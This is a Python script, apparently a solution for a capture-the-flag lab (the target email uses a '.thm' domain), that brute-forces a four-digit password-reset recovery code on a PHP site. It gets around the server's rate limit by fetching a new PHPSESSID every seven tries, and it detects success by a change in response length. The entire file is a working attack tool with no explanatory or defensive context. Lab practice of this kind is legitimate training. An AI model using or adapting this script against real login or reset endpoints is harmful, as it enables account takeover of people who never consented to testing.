import requests

#function retrieves the PHPSESSID given by server when trying to reset password. returns SESSID
def get_phpsessid():

	session = requests.Session()

	response = session.post("http://10.66.172.142:1337/reset_password.php", data={"email": "tester@hammer.thm"})

	return session.cookies.get('PHPSESSID')

#function submits recovery code and phpsession id to server. Returns response text
def submit_recovery_code(phpsessid, recovery_code):

	response = requests.post("http://10.66.172.142:1337/reset_password.php", data={"recovery_code": recovery_code}, cookies={"PHPSESSID": phpsessid})

	return response.text

'''
main function
calls get_phpsessid
creates a 4 digit code with nombers from 0 - 10000
Formats to 4 digits

every 7 digits a new phpsessid is grabbed
JS code on server exists to ratelimit after 8 attempts

Reviews the length of the response
if its equal to all failed responses keep going
once a response is different, you should have success
'''
def main():

	phpsessid = get_phpsessid()
	if not phpsessid:
		print("failed to retrieve PHPSESSID. Exiting...")
		return

	for i in range(10000):
		recovery_code = f"{i:04d}"

		if i % 7 == 0:
			phpsessid = get_phpsessid()
			if not phpsessid:
					print(f"Fauked to retrieve PHPSESSID at attempt {i}. retrying...")
					continue


		response = submit_recovery_code(phpsessid, recovery_code)
		word_count = len(response)

		if word_count != 2196:
			print(f"Success! Recovery Code: {recovery_code}")
			print(f"PHPSESSID: {phpsessid}")
			print(f"Response Text: {response}")
			break

main()